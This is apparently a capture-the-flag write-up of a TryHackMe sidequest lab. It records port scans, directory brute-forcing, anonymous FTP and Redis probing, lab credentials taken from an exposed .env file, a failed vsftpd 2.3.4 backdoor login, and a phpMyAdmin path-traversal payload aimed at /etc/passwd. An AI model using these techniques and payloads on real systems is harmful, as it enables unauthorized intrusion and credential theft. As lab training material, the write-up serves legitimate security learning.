room level: Hard room

note that sidequest difficulty is generally higher than normal rooms, so a mid sidequest is closer to a hard room and a hard sidequest can be pretty hard.

This will be a looong one. Strap in. It says 60 minutes as usual - my guess is ~600 minutes (it was much more btw).

# note: you can skip to line 1032 where we actually get some progress. The first 1000 lines are recon, which came up to be mostly useless (yes, sad).

Your Objective:

>Work inward through the nested host, defeat each layer of confinement, and reach what the crew is really protecting.

Can you unravel all the layers of the Matryoshka?

also, "Find the warm room first."

`sudo nmap -sS aoc`

```text
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
25/tcp   open  smtp
80/tcp   open  http
443/tcp  open  https
1433/tcp open  ms-sql-s
1500/tcp open  vlsi-lm
1501/tcp open  sas-3
1503/tcp open  imtc-mcs
1521/tcp open  oracle
1524/tcp open  ingreslock
1533/tcp open  virtual-places
2121/tcp open  ccproxy-ftp
2222/tcp open  EtherNetIP-1
2301/tcp open  compaqdiag
2323/tcp open  3d-nfsd
3000/tcp open  ppp
3306/tcp open  mysql
4111/tcp open  xgrid
4125/tcp open  rww
4126/tcp open  ddrepl
4129/tcp open  nuauth
5432/tcp open  postgresql
5730/tcp open  unieng
6667/tcp open  irc
8008/tcp open  http
8080/tcp open  http-proxy
8082/tcp open  blackice-alerts
8443/tcp open  https-alt
8888/tcp open  sun-answerbook
9090/tcp open  zeus-admin
9200/tcp open  wap-wsp
```

but we know better than to trust quick syn scans

`ftp aoc`  
Connected to aoc.  
SSH-2.0-OpenSSH_5.3  
ftp> ls  
Not connected.  
ftp> 



for example, accessing http://aoc/ gives us:

```
+OK Welcome.
-ERR command not supported
-ERR command not supported
-ERR command not supported
-ERR command not supported
-ERR command not supported
```

does not rly look like http server...

port 80

if we look at http://aoc:8080/ and view source, we get:

>!-- maintenance note: mod_cgi disabled, traversal mitigations applied -->

we will gobuster this, but wait

http://aoc:8080/dainbodbawboidbaiod returns same page as the main page...

we need to filter response length 207 - let's try ffuf

`ffuf -w /usr/share/wordlists/dirb/common.txt -u http://aoc:8080/FUZZ -fs 207`

nothing. weird...

`gobuster dir -u http://aoc:8080/ -w /usr/share/wordlists/dirb/common.txt -x php,js,txt,bak,php.bak,js.bak --xl 207`

there is also port 8443 (https-alt)

if we type http://aoc:8443/

we get Relay Operator Console (Cypher Stream · internal ops)

we got source code (this is the main parts, not full)

```
const $ = s => document.querySelector(s);
let TOKEN = sessionStorage.getItem("relay_token") || null;
let NODES = [];
let sortKey = "id", sortDir = 1;

async function api(path, opts={}){
  opts.headers = Object.assign({"Content-Type":"application/json"}, opts.headers||{});
  if(TOKEN) opts.headers["Authorization"] = "Bearer "+TOKEN;
  const r = await fetch(path, opts);
  if(r.status === 401){ logout(); throw new Error("unauthorized"); }
  return r.json();
}

async function doLogin(e){
  e.preventDefault();
  $("#loginErr").textContent = "";
  try{
    const r = await fetch("/api/login", {method:"POST",
      headers:{"Content-Type":"application/json"},
      body: JSON.stringify({user:$("#u").value, pass:$("#p").value})});
    const j = await r.json();
    if(!r.ok){ $("#loginErr").textContent = j.error || "login failed"; return false; }
    TOKEN = j.token; sessionStorage.setItem("relay_token", TOKEN);
    enterApp(j.user);
  }catch(err){ $("#loginErr").textContent = "network error"; }
  return false;
}

// auto-login if token already present (survives refresh within the tab)
(async ()=>{
  if(TOKEN){
    try{ const s = await api("/api/session"); if(s.authenticated){ enterApp(s.user); } }
    catch(e){ /* token stale -> stay on login */ }
```

just a quick dir search: `dirsearch -u http://aoc:8443/`

>[11:44:48] 200 -    29B - /robots.txt

yeah /api is there

`dirsearch http://aoc:8443/api/`

```                                                                                  
[11:51:15] 401 -    25B - /api/account                                      
[11:51:28] 401 -    25B - /api/events                                       
[11:51:32] 405 -   153B - /api/login
[11:51:34] 401 -    25B - /api/metrics                                      
[11:51:35] 401 -    25B - /api/nodes                                        
[11:51:39] 401 -    24B - /api/session
```

nothing accessible for now. all say "unauthorized", except for session. which says "authenticated: false" - possible path? maybe..

`nmap -sC -sV aoc` finally finished (1573.14 seconds):

I tried to cut the output to be as short as possible....

```
nmap -sC -sV aoc        
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 11:31 +0100
Nmap scan report for aoc (10.113.128.112)
Host is up (0.026s latency).
Not shown: 968 closed tcp ports (reset)
PORT     STATE SERVICE      VERSION
21/tcp   open  ssh          OpenSSH 5.3 (protocol 2.0)
|_ftp-bounce: ERROR: Script execution failed (use -d to debug)
22/tcp   open  ftp          vsftpd 2.3.4
25/tcp   open  smtp
| fingerprint-strings: 
|   GenericLines: 
|     220 mail.cypher.local ESMTP cypher-relay
|     5.5.2 Error: bad syntax
|     5.5.2 Error: bad syntax
|   GetRequest: 
|     220 mail.cypher.local ESMTP cypher-relay
|     5.5.2 Error: command not recognized
|     5.5.2 Error: bad syntax
|   Hello: 
|     220 mail.cypher.local ESMTP cypher-relay
|     250-mail.cypher.local
|     250-PIPELINING
|     250-SIZE 10485760
|     250-8BITMIME
|     250-ENHANCEDSTATUSCODES
|     HELP
|   Help: 
|     220 mail.cypher.local ESMTP cypher-relay
|     2.0.0 Commands: HELO EHLO MAIL RCPT DATA RSET NOOP VRFY QUIT
|   NULL: 
|_    220 mail.cypher.local ESMTP cypher-relay
| smtp-commands: mail.cypher.local, PIPELINING, SIZE 10485760, 8BITMIME, ENHANCEDSTATUSCODES, HELP
|_ 2.0.0 Commands: HELO EHLO MAIL RCPT DATA RSET NOOP VRFY QUIT
80/tcp   open  pop3
| fingerprint-strings: 
|   GenericLines, HTTPOptions: 
|     +OK Welcome.
|     -ERR command not supported
|     -ERR command not supported
|   NULL: 
|_    +OK Welcome.
443/tcp  open  https?
1433/tcp open  ms-sql-s?
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|   HTTPOptions: 
|     HTTP/1.1 200 OK
|     Server: nginx/1.25.3 
|     Date: Wed, 16 Dec 2026 10:49:27 GMT
|     Content-Type: text/html; charset=utf-8
|     Allow: HEAD, GET, OPTIONS
|     Content-Length: 0
|     Connection: close

1500/tcp open  http         Apache httpd 2.4.49 ((Unix) PHP/5.6.40)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-robots.txt: 4 disallowed entries 
|_/admin /backup /.env /phpinfo.php
|_http-title: Cypher Ops
1501/tcp open  ssh          OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)
1503/tcp open  http         Apache httpd 2.4.57 ((Unix) mod_wsgi/4.9.4 Python/3.10.12)
|_http-server-header: Apache/2.4.57 (Unix) mod_wsgi/4.9.4 Python/3.10.12
|_http-title: Field Node Directory
1521/tcp open  ftp          Serv-U ftpd 6.4
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: ERROR
1524/tcp open  ssh          Dropbear sshd 2016.74 (protocol 2.0)
1533/tcp open  ftp          FileZilla ftpd 0.9.41 beta
2121/tcp open  ccproxy-ftp?
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, NULL, RPCCheck, SSLSessionReq: 
|     220 Cypher Stream archive (read-only).
|   GenericLines: 
|     220 Cypher Stream archive (read-only).
|     Command "" not understood.
|     Command "" not understood.
|   GetRequest: 
|     220 Cypher Stream archive (read-only).
|     Command "GET" not understood.
|     Command "" not understood.
|   HTTPOptions, RTSPRequest: 
|     220 Cypher Stream archive (read-only).
|     Command "OPTIONS" not understood.
|     Command "" not understood.
|   Help: 
|     220 Cypher Stream archive (read-only).
|     214-The following commands are recognized:
|     ABOR ALLO APPE CDUP CWD DELE EPRT EPSV 
|     FEAT HELP LIST MDTM MFMT MKD MLSD MLST 
|     MODE NLST NOOP OPTS PASS PASV PORT PWD 
|     QUIT REIN REST RETR RMD RNFR RNTO SITE 
|     SIZE STAT STOR STOU STRU SYST TYPE USER 
|     XCUP XCWD XMKD XPWD XRMD 
|_    Help command successful.
2222/tcp open  ssh          OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 82:40:2a:57:6c:9f:b3:8d:66:7d:b8:2a:80:81:46:69 (ECDSA)
|_  256 72:e0:48:c2:64:fc:b7:a5:ba:f8:7e:74:f7:01:0f:cc (ED25519)
2301/tcp open  redis        Redis key-value store
2323/tcp open  ftp          vsftpd 2.3.4
3000/tcp open  http         nginx
|_http-title: Relay Admin
|_http-server-header: nginx 
3306/tcp open  http         nginx
|_http-trane-info: Problem with XML parsing of /evox/about
|_http-title: Cypher Stream \xE2\x80\x94 Node Status
4111/tcp open  ssh          Dropbear sshd 2016.74 (protocol 2.0)
4125/tcp open  http         Apache httpd 2.4.49 ((Unix) PHP/5.6.40)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-title: Cypher Ops
|_http-server-header: Apache/2.4.49 (Unix) PHP/5.6.40
4126/tcp open  ftp          Serv-U ftpd 6.4
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: ERROR
4129/tcp open  ssh          libssh 0.8.3 (protocol 2.0)
5432/tcp open  http         nginx
|_http-title: Cypher Ops Wiki
5730/tcp open  unieng?
6667/tcp open  http         nginx
8008/tcp open  http         nginx
|_http-title: Cypher Relay API Reference
8080/tcp open  http         Apache httpd 2.4.49
|_http-server-header: Apache/2.4.49 
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Site doesn't have a title (text/html).
8082/tcp open  http         nginx
|_http-trane-info: Problem with XML parsing of /evox/about
|_http-title: Cypher Stream &mdash; Relay Build Pipeline
8443/tcp open  https-alt    nginx/1.25.3 
|_http-title: Relay Operator Console
|_http-server-header: nginx/1.25.3 
| fingerprint-strings: 
|   SSLSessionReq:
|     <h1>Error response</h1>
|     <p>Error code: 400</p>
|     <p>Message: Bad request syntax ('
|     &lt;=
|     ').</p>
|   SSLv23SessionReq: 
|     <h1>Error response</h1>
|     <p>Error code: 400</p>
|     <p>Message: Bad HTTP/0.9 request type ('
|   TLSSessionReq: 
|     <h1>Error response</h1>
|     <p>Error code: 400</p>
|
8888/tcp open  http         nginx
|_http-trane-info: Problem with XML parsing of /evox/about
|_http-title: Cypher Stream Status
9090/tcp open  http         nginx
|_http-trane-info: Problem with XML parsing of /evox/about
|_http-title: \xE2\x9D\x84 Cypher Stream \xE2\x80\x94 Metrics
9200/tcp open  http         Werkzeug httpd 3.1.9 (Python 3.12.16)
|_http-title: Site doesn't have a title (application/json).

5 services unrecognized despite returning data. 

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1573.14 seconds
```

I will just slowly go through the most interesting ones and then we can see...

port 1500 is by FAR the most interesting

```
1500/tcp open  http         Apache httpd 2.4.49 ((Unix) PHP/5.6.40)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-robots.txt: 4 disallowed entries 
|_/admin /backup /.env /phpinfo.php
|_http-title: Cypher Ops

port
```

`dirsearch -u http://aoc:1500/`

```
[18:34:08] 200 -   311B - /.env                                             
[18:34:30] 200 -   137B - /admin                                            
[18:35:41] 200 -   171B - /phpinfo.php                                      
[18:35:43] 200 -   146B - **/phpmyadmin/**                                    
[18:35:51] 200 -    88B - /robots.txt
```

#### http://aoc:1500/admin
 - the most trash-looking sign in form
 - tried admin:admin - Invalid credentials.
 - possibly hydra bruteforce
 
#### http://aoc:1500/backup
 - "Not Found"
 - I dont believe so `dirsearch -u http://aoc:1500/backup/` - nothing
 - leave it for later, probably not very important
 
#### http://aoc:1500/.env
  - very fruitful, insane find

>APP_ENV=production APP_DEBUG=false DB_HOST=127.0.0.1 DB_DATABASE=cypher_ops DB_USERNAME=ops_svc DB_PASSWORD=S3rv1ce!Ops2024 SECRET_KEY=b4d1dea0cafef00ddeadbeef0012 RELAY_DEPLOY_USER=relay RELAY_DEPLOY_PASS=Cypher2023! # relay deploy acct (pre-cutover) -- ROTATE after CR-0312 REDIS_URL=redis://127.0.0.1:6379/0 

new info:
 - production db + user:pass - cypher_ops DB, ops_svc:S3rv1ce!Ops2024
 - some secret key: b4d1dea0cafef00ddeadbeef0012
 - realay user:pass - relay:Cypher2023!
 - port 6379 hosts redis - this port was not found with nmap

but we did find some redis already:  
>2301/tcp open  redis        Redis key-value store


#### http://aoc:1500/phpinfo.php
 - not mind-blowing, but it's awful to have this public - hints at lenient security

PHP Version 5.6.40  
System	Linux cypher 3.10.0  
DOCUMENT_ROOT	/var/www/html  
 

#### http://aoc:1500/phpmyadmin/
 - /phpMyAdmin 4.8.1
 - params in URL

http://aoc:1500/phpmyadmin/?pma_username=admin&pma_password=admin

there is no failed login response and no reaction to XSS

`sqlmap -u 'http://aoc:1500/phpmyadmin/?pma_username=admin&pma_password=password'`

nothing. so I turned it up a notch

`sqlmap -u 'http://aoc:1500/phpmyadmin/?pma_username=admin&pma_password=password' --level=2 --risk=3`

parameters seem to not be injectible.

before we do the .env stuff

let's get ports 80 (POP3) and 25 (SMTP) out of the way:

`nc aoc 80`
 - seems super dead - "command not supported" for basic things

`nc aoc 25`
 - 220 mail.cypher.local ESMTP cypher-relay
 - not useful, just recon

nothing interesting.

#### interjection (1433/tcp open  ms-sql-s?)

I stumbled upon this:

Incident Desk at http://aoc:1433/
 - SIEM with 50 total alerts, 4 open - 1 critical - some HW faults with node "nodell"
 

Just a few alerts 

>Scheduled rotation of the archive 'backup' account as part of the ongoing post-cutover credential hygiene. The previous 'backup / Backup#2024' pair is now invalid;

> hardcoded credentials...moved them to the vault (vault://relay/...)


>The old 'ops_svc / Relay#2023' pair no longer works.


#### utilizing leaked DB user + pass from port 1500 (/.env)

what we know
 - production db + user:pass - cypher_ops DB, ops_svc:S3rv1ce!Ops2024
 - some secret key: b4d1dea0cafef00ddeadbeef0012
 - realay user:pass - relay:Cypher2023!
 - port 6379 hosts redis - this port was not found with nmap
 - there is also 2301/tcp open  redis        Redis key-value store

none of the creds dont work for http://aoc:1500/admin

the new redis at port 6379
 - this is the default redis port
 - not accessible from our machine
 
the redis at port 2301
 - `redis-cli -h aoc -p 2301` - we can connect

``` 
aoc:2301> INFO
# Server
redis_version:6.0.5
os:Linux 3.10.0
role:master
connected_clients:1
aoc:2301> KEYS *
1) "job:build:204"
2) "job:build:203"
3) "lock:ingest"
```

#### Relay Admin at http://aoc:3000/
 - "Invalid credentials." - sad

#### Relay Operator Console at http://aoc:8443/
 - does not take our relay creds (or ops_svc either)
 - tried a few different years, also no.
 - likely would be super easy to bruteforce -> quite promising

we also know it's source code, from which we know it uses Bearer token.

possible JWT token forgery - we have the secret key from .env - could try making our own JWT. With this forged Bearer, we would try the /api/ stuff


possible ways further
 - test both relay services against a likely pass structure - Cypher[year][special character]
 - JWT forgery


3hr mark - let's take a break (you reading this should stretch aswell)


#### other http servers

node directory (1503), node status (3306), status (8888), metrics (9090), generic werkzeug http (9200)

tried to inject anything anywhere...

node directory - search nodes, injection failed  
node status - nothing to inject
status - tried to inject email field, but unable to intercept (probably dead button)  
werkzeug - nothing to inject

`dirsearch -u http://aoc:9200/`

```
[09:18:34] Scanning:                                                                                                                         
[09:18:41] 200 -   654B - /_cat/indices                                     
[09:18:41] 200 -   390B - /_cluster/health     
```

```
green open relay-logs-2024.03 x3Ka9mVqT1uPdLeC0w8tZQ 1 1 51904 0 231.4mb 231.4mb
green open node-telemetry p0Lb7sQwRme2Yh4Nf6dKxA 1 1 17260 0 69.8mb 69.8mb
green open ingest-audit m5Jq1cZtReu8Wo3Pa7bLdQ 1 1 2561 0 11.8mb 11.8mb
green open operator-events t9Yd2fRkQne1Xa6Mc0wPbA 1 1 742 0 4.1mb 4.1mb
yellow open builder-manifests w2Hn8vQzRfa4Ue7Lb1cKdA 1 1 1544 0 22.6mb 22.6mb
green open cache-stats c4Rf6tQyReb3Wa9Nd2cLpA 1 0 512 0 1.6mb 1.6mb
green open portal-access a7Pt3xQwRfc5Yb1Nd8wKpL 1 1 8820 0 27.3mb 27.3mb
green open gate-auth g5At2wQxRfd6Zb3Nc9wLpM 1 1 3310 0 9.9mb 9.9mb
green open mail-audit e8Mt4yQzRfe7Ac5Nd1wMpN 1 1 1190 0 4.7mb 4.7mb
```

/_cluster/health is basically the same as node metrics

#### redis (2301)

`redis-cli -h aoc -p 2301`

```
aoc:2301> GET job:build:204
"queued"

aoc:2301> GET lock:ingest
"1"

--this means ingest is locked (maybe it does something)

aoc:2301> INFO keyspace
# Server
redis_version:6.0.5
os:Linux 3.10.0
role:master
connected_clients:1
```

back to FTP then

#### FTPs

ports: 2121 - „Cypher Stream archive", 1521 and 4126 - Serv-U 6.4, 22 and 2323 - vsftpd 2.3.4

vsftpd 2.3.4 is a version of the Very Secure FTP Daemon infamous for a critical supply-chain backdoor (username containing a smileyface `:)`) tracked as CVE-2011-2523



```
└─$ ftp -p aoc 2121
Connected to aoc.
220 Cypher Stream archive (read-only).
Name (aoc:richardlvisrdce): anonymous
331 Username ok, send password.
Password: anonymous
ftp> ls
229 Entering extended passive mode (|||30010|).
150 File status okay. About to open data connection.
-rw-r--r--   1 root     root           66 Dec 17 08:08 README.txt
-rw-r--r--   1 root     root           49 Dec 17 08:08 manifest-2021.txt
226 Transfer complete.

ftp> 
```

what do you think was in the files?

yep. nothing. (also tried binwalk on them)

```
cat manifest-2021.txt
archived ransom manifest batch 2021 — redacted

cat README.txt       
Cypher Stream cold archive. Read-only. Historical manifests only.
```

other services had some shenanigans going on...

```
ftp -p aoc 1521                                                
Connected to aoc.
220 Serv-U FTP Server v6.4 ready.
Name (aoc:richardlvisrdce): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||48921|)
ftp: Can't connect to `10.113.176.159:48921': Connection refused


ftp -p aoc 4126
Connected to aoc.
220 Serv-U FTP Server v6.4 ready.
Name (aoc:richardlvisrdce): anonymous
421 Service not available, remote server has closed connection.
ftp: Login failed
 
```

the backdoor did not work

```
ftp -p aoc 22  
Connected to aoc.
220 (vsFTPd 2.3.4)
Name (aoc:richardlvisrdce): :)
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed
```

#### back to port 9200 - the weirdly unauthenticated werkzeug http server

I let deepseek give me some useful paths to curl and then gave the most interesting info back to it.

```
curl -s 'http://aoc:9200/cache-stats/_search?size=100&pretty' | jq '.hits.hits[]._source'

curl -s 'http://aoc:9200/node-telemetry/_search?q=warm&size=50&pretty' | jq '.hits.hits[]._source'
curl -s 'http://aoc:9200/node-telemetry/_search?q=hot&size=50&pretty' | jq '.hits.hits[]._source'

curl -s 'http://aoc:9200/gate-auth/_search?size=100&pretty' | jq '.hits.hits[]._source'
curl -s 'http://aoc:9200/portal-access/_search?size=100&pretty' | jq '.hits.hits[]._source'

curl -s 'http://aoc:9200/builder-manifests/_search?size=100&pretty' | jq '.hits.hits[]._source'


curl -s 'http://aoc:9200/mail-audit/_search?size=100&pretty' | jq '.hits.hits[]._source'
```

>CR-0312 cutover done - new port map published (portal 21, ssh 443, cache 80, console 8443)

>from commit log: cutover: scramble service ports (CR-0312)

the warm room, is likely the "eu-west hot-metrics cache" - this one:

>eu-west · cache-1 · keys 3188 · hit_rate 0.99 

tried some weird suggested commands on port 80 (nc aoc 80) - but no


we now look at port 8082 (Relay build pipeline) closer with this info...

>#388 release: cut relay-core 2.8.0 — scramble service ports (CR-0312)

>#387 infra: publish new port map to ops wiki <- map in ops wiki on 5432?

>#389 infra: realign status check to new port map

if we cross reference the scrambles (I wont bore you with that)  
it looks like port 443 could be either SSH or an http portal that is being referenced a lot (portal could also be port 21)

#### Cypher ops wiki on port 5432

http://aoc:5432/#/overview

there is so much useful information, but...

the wiki has a meta-comment from JS:

>// Pure client-side wiki. Content is lore + deliberate FALSE LEADS that reinforce
the other decoys ... No backend, nothing here advances the challenge.

the "authoritative current port map."

| Service        | Port | Info                                         |
|----------------|------|----------------------------------------------|
| portal (HTTP)  | 21   | public node lookup + status                  |
| drop / FTP     | 22   | anonymous telemetry drop (2122 on playground mirror) |
| gate SSH       | 443  | operator jump host                           |
| cache (Redis)  | 80   | hot metrics, populated from signed manifests |
| status         | 8080 | health page                                  |
| console        | 8443 | authenticated read-only dashboard            |

it also, in short, says all the credentials or secrets we found are useless now. I would still look into the JWT forgery though.

we also see port 80, which we previously tried as pop3 and other - it is redis


TLDR: redis on port 80, any creds are useless (rotated) + they don't even use creds anymore.

#### going through the port map



#### port 80 - is this even redis?

deepseek is not very helpful and this service is super frustrating...

```
$ redis-cli -h aoc -p 80 INFO
OK Welcome.                                                                                                                                      
$ redis-cli -h aoc -p 80 KEYS '*'
OK Welcome.
```

"OK welcome" my ***... plus "command not supported"

also tried pop3 again

`(echo "STAT"; echo "LIST"; echo "RETR 1"; echo "QUIT") | nc aoc 80`

+OK Welcome.  
-ERR command not supported  
-ERR command not supported  
-ERR command not supported  
-ERR command not supported

#### port 443 - this is ?not? ssh

ssh -p 443 ops_svc@aoc
Connection closed by 10.113.176.159 port 443

ssh -p 443 operator@aoc
Connection closed by 10.113.176.159 port 443

ssh -vvv -p 443 ops_svc@aoc 2>&1 | tail -40  

OpenSSH_10.6p1 Debian-1, OpenSSL 3.6.5 29 Sep 2026  

debug1: Connection established.  
debug1: Local version string SSH-2.0-OpenSSH_10.6p1 Debian-1  
kex_exchange_identification: Connection closed by remote host  
Connection closed by 10.113.176.159 port 443


#### port map conclusion

empirically, the port map seems to be fake. lol, as advertised on the wiki with: "nothing here advances the challenge"

#### next up

phpmyadmin (port 1500) CVE-2018-12613 / LFI "?target=db_sql.php%253f/../../../../etc/passwd"

JWT forgery (port 8443) - try /api/session, then others



#### full port scan

yes, we did not actually scan it all, i just realized

`nmap -Pn -p- -T4 -oN full-scan.txt aoc`

PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
25/tcp   open  smtp
80/tcp   open  http
443/tcp  open  https
1433/tcp open  ms-sql-s
1500/tcp open  vlsi-lm
1501/tcp open  sas-3
1502/tcp open  shivadiscovery
1503/tcp open  imtc-mcs
1504/tcp open  evb-elm
1505/tcp open  funkproxy
1506/tcp open  utcd
1507/tcp open  symplex
1508/tcp open  diagmond
1509/tcp open  robcad-lm
1510/tcp open  mvx-lm
1511/tcp open  3l-l1
1512/tcp open  wins
1513/tcp open  fujitsu-dtc
1514/tcp open  fujitsu-dtcns
1515/tcp open  ifor-protocol
1516/tcp open  vpad
1517/tcp open  vpac
1518/tcp open  vpvd
1519/tcp open  vpvc
1520/tcp open  atm-zip-office
1521/tcp open  oracle
1522/tcp open  rna-lm
1523/tcp open  cichild-lm
1524/tcp open  ingreslock
1525/tcp open  orasrv
1526/tcp open  pdap-np
1528/tcp open  mciautoreg
1529/tcp open  support
1530/tcp open  rap-service
1531/tcp open  rap-listen
1532/tcp open  miroconnect
1533/tcp open  virtual-places
1534/tcp open  micromuse-lm
1535/tcp open  ampr-info
1536/tcp open  ampr-inter
1537/tcp open  sdsc-lm
1538/tcp open  3ds-lm
1539/tcp open  intellistor-lm
1540/tcp open  rds
1541/tcp open  rds2
1542/tcp open  gridgen-elmd
1543/tcp open  simba-cs
1544/tcp open  aspeclmd
1545/tcp open  vistium-share
1546/tcp open  abbaccuray
1547/tcp open  laplink
1548/tcp open  axon-lm
1549/tcp open  shivahose
2121/tcp open  ccproxy-ftp
2222/tcp open  EtherNetIP-1
2300/tcp open  cvmmon
2301/tcp open  compaqdiag
2302/tcp open  binderysupport
2303/tcp open  proxy-gateway
2304/tcp open  attachmate-uts
2305/tcp open  mt-scaleserver
2306/tcp open  tappi-boxnet
2307/tcp open  pehelp
2308/tcp open  sdhelp
2309/tcp open  sdserver
2310/tcp open  sdclient
2311/tcp open  messageservice
2312/tcp open  wanscaler
2313/tcp open  iapp
2314/tcp open  cr-websystems
2315/tcp open  precise-sft
2316/tcp open  sent-lm
2318/tcp open  cadencecontrol
2319/tcp open  infolibria
2320/tcp open  siebel-ns
2321/tcp open  rdlap
2322/tcp open  ofsd
2323/tcp open  3d-nfsd
2324/tcp open  cosmocall
2325/tcp open  ansysli
2326/tcp open  idcp
2327/tcp open  xingcsm
2328/tcp open  netrix-sftm
2329/tcp open  nvd
2330/tcp open  tscchat
2331/tcp open  agentview
2332/tcp open  rcc-host
2333/tcp open  snapp
2334/tcp open  ace-client
2335/tcp open  ace-proxy
2336/tcp open  appleugcontrol
2337/tcp open  ideesrv
2338/tcp open  norton-lambert
2339/tcp open  3com-webview
2340/tcp open  wrs_registry
2341/tcp open  xiostatus
2342/tcp open  manage-exec
2343/tcp open  nati-logos
2344/tcp open  fcmsys
2345/tcp open  dbm
2346/tcp open  redstorm_join
2347/tcp open  redstorm_find
2348/tcp open  redstorm_info
2349/tcp open  redstorm_diag
3000/tcp open  ppp
3306/tcp open  mysql
4100/tcp open  igo-incognito
4101/tcp open  brlp-0
4102/tcp open  brlp-1
4103/tcp open  brlp-2
4104/tcp open  brlp-3
4105/tcp open  shofarplayer
4107/tcp open  j-ac
4108/tcp open  accel
4109/tcp open  izm
4110/tcp open  g2tag
4111/tcp open  xgrid
4112/tcp open  apple-vpns-rp
4113/tcp open  aipn-reg
4114/tcp open  jomamqmonitor
4115/tcp open  cds
4116/tcp open  smartcard-tls
4117/tcp open  hillrserv
4118/tcp open  netscript
4119/tcp open  assuria-slm
4120/tcp open  minirem
4121/tcp open  e-builder
4122/tcp open  fprams
4123/tcp open  z-wave
4124/tcp open  tigv2
4125/tcp open  rww
4126/tcp open  ddrepl
4127/tcp open  unikeypro
4128/tcp open  nufw
4129/tcp open  nuauth
4130/tcp open  fronet
4131/tcp open  stars
4132/tcp open  nuts_dem
4133/tcp open  nuts_bootp
4134/tcp open  nifty-hmi
4135/tcp open  cl-db-attach
4136/tcp open  cl-db-request
4137/tcp open  cl-db-remote
4138/tcp open  nettest
4139/tcp open  thrtx
4140/tcp open  cedros_fds
4141/tcp open  oirtgsvc
4142/tcp open  oidocsvc
4143/tcp open  oidsr
4144/tcp open  wincim
4145/tcp open  vvr-control
4146/tcp open  tgcconnect
4147/tcp open  vrxpservman
4148/tcp open  hhb-handheld
4149/tcp open  agslb
5432/tcp open  postgresql
5700/tcp open  supportassist
5701/tcp open  unknown
5702/tcp open  unknown
5703/tcp open  unknown
5704/tcp open  unknown
5705/tcp open  storageos
5706/tcp open  unknown
5707/tcp open  unknown
5708/tcp open  unknown
5709/tcp open  unknown
5710/tcp open  unknown
5711/tcp open  unknown
5712/tcp open  unknown
5713/tcp open  proshareaudio
5714/tcp open  prosharevideo
5715/tcp open  prosharedata
5716/tcp open  prosharerequest
5717/tcp open  prosharenotify
5719/tcp open  dpm-agent
5720/tcp open  ms-licensing
5721/tcp open  dtpt
5722/tcp open  msdfsr
5723/tcp open  omhs
5724/tcp open  omsdk
5725/tcp open  ms-ilm
5726/tcp open  ms-ilm-sts
5727/tcp open  asgenf
5728/tcp open  io-dist-data
5729/tcp open  openmail
5730/tcp open  unieng
5731/tcp open  unknown
5732/tcp open  unknown
5733/tcp open  unknown
5734/tcp open  unknown
5735/tcp open  unknown
5736/tcp open  unknown
5737/tcp open  unknown
5738/tcp open  unknown
5739/tcp open  unknown
5740/tcp open  unknown
5741/tcp open  ida-discover1
5742/tcp open  ida-discover2
5743/tcp open  watchdoc-pod
5744/tcp open  watchdoc
5745/tcp open  fcopy-server
5746/tcp open  fcopys-server
5747/tcp open  tunatic
5748/tcp open  tunalyzer
5749/tcp open  unknown
6667/tcp open  irc
7300/tcp open  swx
7301/tcp open  swx
7302/tcp open  swx
7303/tcp open  swx
7304/tcp open  swx
7305/tcp open  swx
7306/tcp open  swx
7307/tcp open  swx
7308/tcp open  swx
7309/tcp open  swx
7310/tcp open  swx
7311/tcp open  swx
7312/tcp open  swx
7313/tcp open  swx
7314/tcp open  swx
7315/tcp open  swx
7316/tcp open  swx
7317/tcp open  swx
7318/tcp open  swx
7319/tcp open  swx
7320/tcp open  swx
7321/tcp open  swx
7322/tcp open  swx
7323/tcp open  swx
7324/tcp open  swx
7325/tcp open  swx
7326/tcp open  icb
7327/tcp open  swx
7328/tcp open  swx
7329/tcp open  swx
7330/tcp open  swx
7331/tcp open  swx
7332/tcp open  swx
7334/tcp open  swx
7335/tcp open  swx
7336/tcp open  swx
7337/tcp open  swx
7338/tcp open  swx
7339/tcp open  swx
7340/tcp open  swx
7341/tcp open  swx
7342/tcp open  swx
7343/tcp open  swx
7344/tcp open  swx
7345/tcp open  swx
7346/tcp open  swx
7347/tcp open  swx
7348/tcp open  swx
7349/tcp open  swx
8008/tcp open  http
8080/tcp open  http-proxy
8082/tcp open  blackice-alerts
8443/tcp open  https-alt
8888/tcp open  sun-answerbook
8929/tcp open  unknown
9090/tcp open  zeus-admin
9200/tcp open  wap-wsp
9443/tcp open  tungsten-https
9600/tcp open  micromuse-ncpw
9601/tcp open  unknown
9602/tcp open  unknown
9603/tcp open  unknown
9604/tcp open  unknown
9605/tcp open  unknown
9606/tcp open  unknown
9607/tcp open  unknown
9608/tcp open  unknown
9609/tcp open  unknown
9610/tcp open  unknown
9611/tcp open  unknown

# skip here (don't mind the 300 ports)

most of the ports are decoys and fall into a cluster pattern like this: 1500–1549, 2300–2349, 4100–4149, ... which hints at the tool `portspoof` being used here, which answers with a fake banner for every port in the range
---
editorial note: We're at the end of AoC and an actually good writeup has been published. The guy suggests this:

source:[Kulsum Siddique's SQ6 writeup](https://medium.com/@kulsumsiddique/tryhackme-sq6-the-matryoshka-dont-get-lost-in-the-noise-0050de75260e)

```
Banner-grabbing is useless (portspoof fakes them). What works is a body-hash dedup: fetch every port’s HTTP root, hash the body, and group by title. Decoys return byte-identical pages and collapse into one hash, so a unique hash is a real app.

